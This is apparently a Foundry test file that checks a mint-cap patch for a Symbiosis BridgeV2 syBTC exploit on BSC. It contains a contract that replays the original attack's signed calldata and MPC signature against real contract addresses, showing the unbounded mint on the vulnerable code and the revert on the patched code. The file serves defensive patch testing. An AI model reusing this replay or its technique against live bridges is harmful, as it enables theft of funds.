// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Symbiosis BridgeV2 syBTC mint (BSC, Sept 2026).
//
// The fix (patch/fix.diff): Synthesis.metaMintSyntheticTokenBTC calls
// _requireMintCap(syBTC, amount) before minting. The synt's total supply plus the signed
// amount must stay within mintCap[synt] (set by the owner with setMintCap), and an unset cap
// allows no BTC mint. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. It is etched over the Synthesis implementation behind the proxy.
//
// Run offline: _shared/run_poc.sh 2026-09-SymbiosisBridgeV2SyBtc_exp -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IBridgeV2Like {
    function receiveRequestV2Signed(bytes memory callData, address receiveSide, bytes memory signature) external;
}

struct MetaMintTransactionBTC {
    uint256 stableBridgingFee;
    uint256 amount;
    uint64 serial;
    bytes32 crossChainID;
    bytes32 externalID;
    address tokenReal;
    uint256 chainID;
    address to;
    address receiveSide;
    bytes receiveSideCalldata;
    uint256 receiveSideOffset;
}

interface ISynthesisPatched {
    function owner() external view returns (address);
    function bridge() external view returns (address);
    function realToMintSerialBTC(address tokenReal) external view returns (uint64);
    function mintCap(address stoken) external view returns (uint256);
    function setMintCap(address stoken, uint256 cap) external;
    function metaMintSyntheticTokenBTC(MetaMintTransactionBTC memory tx_) external;
}

address constant P_ATTACKER = 0x025122b60470EEe9e7947fbD922FE0d35F5d3Ba2;
address constant P_BRIDGE_V2 = 0xb8f275fBf7A959F4BCE59999A2EF122A099e81A8;
address constant P_SYNTHESIS = 0x6B1bbd301782FF636601fC594Cd7Bfe74871bfaA;
address constant P_SYNTHESIS_IMPL = 0x24f6f8Ee4Af3a1A277EC1648133df87b1B582dd9;
address constant P_SYBTC = 0xA67c48F86Fc6d0176Dca38883CA8153C76a532c7;
address constant P_TOKEN_REAL = 0x1DfC1e32d75b3f4Cb2F2B1BCEcAD984E99eeba05;
uint256 constant P_SYBTC_CHAIN_ID = 3652501241; // chainID field of the live payload
uint64 constant P_SERIAL = 7923;
uint256 constant P_MINTED_RAW = 4_611_686_018_427_388_234; // 2^62 + 330
// Synthesis owner at block 121,198,121 (OwnableUpgradeable._owner, slot 51), read from a BSC
// archive node. anvil_state.json was warmed by the exploit only, which never reads this slot.
address constant P_SYNTHESIS_OWNER = 0x60b9be4FE2bd7b012A3bF64bdD49c907F54276EA;

/// The attack from test/SymbiosisBridgeV2SyBtc_exp.sol, unchanged (same calldata, same MPC signature).
contract SymbiosisPatchAttacker {
    bytes private constant INNER_CALLDATA =
        hex"cfd7bc0900000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000400000000000014a0000000000000000000000000000000000000000000000000000000000001ef3aae99f924ef508b302ea4cc5eea0d3ebdc943327e0d9d4b9278a76d883e77b8698f814790d49948d299c072fd8238bf3176db16319cccd1cda9aa025f08818810000000000000000000000001dfc1e32d75b3f4cb2f2b1bcecad984e99eeba0500000000000000000000000000000000000000000000000000000000d9b4bef9000000000000000000000000025122b60470eee9e7947fbd922fe0d35f5d3ba20000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000016000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000";

    bytes private constant MPC_SIGNATURE =
        hex"334f3eabb70ac7d9dd3e49e9fc036e78c68ccf97599a9f04ab6f304ffe5f6bfa21e0291e2b96bff87322246c0d50f621a1974577d1e19357ba0c63e667bcc1de1b";

    function attack() external {
        IBridgeV2Like(P_BRIDGE_V2).receiveRequestV2Signed(INNER_CALLDATA, P_SYNTHESIS, MPC_SIGNATURE);
    }
}

contract SymbiosisBridgeV2SyBtcPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x24f6f8ee4af3a1a277ec1648133df87b1b582dd9.hex";
    ISynthesisPatched constant SYNTH = ISynthesisPatched(P_SYNTHESIS);
    IERC20Like constant SYBTC = IERC20Like(P_SYBTC);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 121_198_121);
        vm.label(P_SYNTHESIS, "Synthesis proxy");
        vm.label(P_SYNTHESIS_IMPL, "Synthesis impl");
        vm.label(P_BRIDGE_V2, "BridgeV2 proxy");
        vm.label(P_SYBTC, "syBTC");
    }

    function _applyPatch() internal {
        vm.etch(P_SYNTHESIS_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Restores the real owner slot that the fork snapshot did not capture.
    function _owner() internal returns (address) {
        vm.store(P_SYNTHESIS, bytes32(uint256(51)), bytes32(uint256(uint160(P_SYNTHESIS_OWNER))));
        assertEq(SYNTH.owner(), P_SYNTHESIS_OWNER);
        return P_SYNTHESIS_OWNER;
    }

    function _honestMint(address to, uint256 amount, bytes32 externalID) internal {
        MetaMintTransactionBTC memory t;
        t.amount = amount;
        t.serial = SYNTH.realToMintSerialBTC(P_TOKEN_REAL);
        t.externalID = externalID;
        t.tokenReal = P_TOKEN_REAL;
        t.chainID = P_SYBTC_CHAIN_ID;
        t.to = to;
        vm.prank(SYNTH.bridge());
        SYNTH.metaMintSyntheticTokenBTC(t);
    }

    /// Control: on the original code the signed receive mints 2^62 + 330 raw syBTC to the attacker.
    function test_vulnerable_unboundedMint() public {
        uint256 before = SYBTC.balanceOf(P_ATTACKER);
        new SymbiosisPatchAttacker().attack();
        uint256 minted = SYBTC.balanceOf(P_ATTACKER) - before;
        emit log_named_decimal_uint("vulnerable: syBTC minted to attacker", minted, 8);
        assertEq(minted, P_MINTED_RAW, "original Synthesis mints the signed amount");
        assertEq(SYNTH.realToMintSerialBTC(P_TOKEN_REAL), P_SERIAL + 1, "serial consumed");
    }

    /// The same attack against the patched Synthesis reverts: nothing minted, serial unused.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 balBefore = SYBTC.balanceOf(P_ATTACKER);
        uint256 supplyBefore = SYBTC.totalSupply();
        assertEq(SYNTH.mintCap(P_SYBTC), 0, "no cap configured at the fork block");

        SymbiosisPatchAttacker attacker = new SymbiosisPatchAttacker();
        vm.expectRevert(bytes("Symb: mint cap"));
        attacker.attack();

        emit log_named_decimal_uint("patched: attacker syBTC (unchanged)", SYBTC.balanceOf(P_ATTACKER), 8);
        assertEq(SYBTC.balanceOf(P_ATTACKER), balBefore, "attacker receives no syBTC");
        assertEq(SYBTC.totalSupply(), supplyBefore, "syBTC supply unchanged");
        assertEq(SYNTH.realToMintSerialBTC(P_TOKEN_REAL), P_SERIAL, "serial 7923 still unused");
    }

    /// With a cap configured by the owner, the signed 2^62 + 330 amount still does not fit.
    function test_patched_configuredCapStillBlocksHugeMint() public {
        _applyPatch();
        uint256 supplyBefore = SYBTC.totalSupply();
        uint256 cap = supplyBefore + 100e8; // room for 100 BTC of honest mints
        vm.prank(_owner());
        SYNTH.setMintCap(P_SYBTC, cap);
        assertEq(SYNTH.mintCap(P_SYBTC), cap);

        SymbiosisPatchAttacker attacker = new SymbiosisPatchAttacker();
        vm.expectRevert(bytes("Symb: mint cap"));
        attacker.attack();
        assertEq(SYBTC.totalSupply(), supplyBefore, "syBTC supply unchanged");
    }

    /// Honest BTC mints still work under the cap, and the owner-only setter is guarded.
    function test_patched_honestMintUnderCapWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");

        address owner = _owner();
        vm.prank(alice);
        vm.expectRevert("Ownable: caller is not the owner");
        SYNTH.setMintCap(P_SYBTC, type(uint256).max);

        uint256 supplyBefore = SYBTC.totalSupply();
        vm.prank(owner);
        SYNTH.setMintCap(P_SYBTC, supplyBefore + 1e8); // 1 BTC of headroom

        _honestMint(alice, 0.5e8, keccak256("honest-mint-1"));
        assertEq(SYBTC.balanceOf(alice), 0.5e8, "alice receives 0.5 syBTC");
        assertEq(SYNTH.realToMintSerialBTC(P_TOKEN_REAL), P_SERIAL + 1, "serial advanced");
        assertEq(SYBTC.totalSupply(), supplyBefore + 0.5e8);

        // 0.6 more would exceed the 1 BTC of headroom: the whole call reverts, serial unchanged.
        MetaMintTransactionBTC memory t;
        t.amount = 0.6e8;
        t.serial = P_SERIAL + 1;
        t.externalID = keccak256("honest-mint-2");
        t.tokenReal = P_TOKEN_REAL;
        t.chainID = P_SYBTC_CHAIN_ID;
        t.to = alice;
        address bridge = SYNTH.bridge();
        vm.prank(bridge);
        vm.expectRevert(bytes("Symb: mint cap"));
        SYNTH.metaMintSyntheticTokenBTC(t);
        assertEq(SYNTH.realToMintSerialBTC(P_TOKEN_REAL), P_SERIAL + 1, "serial unchanged");

        // Exactly the remaining 0.5 fits.
        _honestMint(alice, 0.5e8, keccak256("honest-mint-3"));
        assertEq(SYBTC.balanceOf(alice), 1e8, "alice holds 1 syBTC");
    }
}
